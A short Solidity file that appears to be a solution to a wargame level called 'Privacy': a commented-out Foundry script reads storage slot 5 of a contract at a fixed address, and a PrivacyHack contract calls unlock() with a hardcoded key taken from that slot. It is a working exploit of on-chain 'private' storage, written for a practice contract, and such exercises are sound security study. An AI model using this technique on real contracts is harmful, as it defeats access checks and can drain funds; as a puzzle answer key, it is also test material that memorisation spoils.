// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Privacy} from "z_levels/Privacy.sol";
// import {Script} from "forge-std/Script.sol";
// import {console} from "forge-std/console.sol";

// contract PrivacyScript is Script{

//     Privacy public privacy = Privacy(0x73379d8B82Fda494ee59555f333DF7D44483fD58);

//     function run() external{
//         vm.startBroadcast(vm.envUint("PRIVATE_KEY"));
//         bytes32 key = vm.sload(address(privacy),bytes32(uint256(5)));
//         privacy.unlock(bytes16(key));
//         vm.stopBroadcast();
//     }
// }


contract PrivacyHack{

    Privacy privacy;

    constructor(address _target){
        privacy = Privacy(_target);
    }

    function attack() external{
        bytes32 key = bytes32(uint256(0xed382618c213146bd6f2d54c8be6e80f3e8bcd6881fe1e66ed791be54f1aac52));
        privacy.unlock(bytes16(key));
    }

}


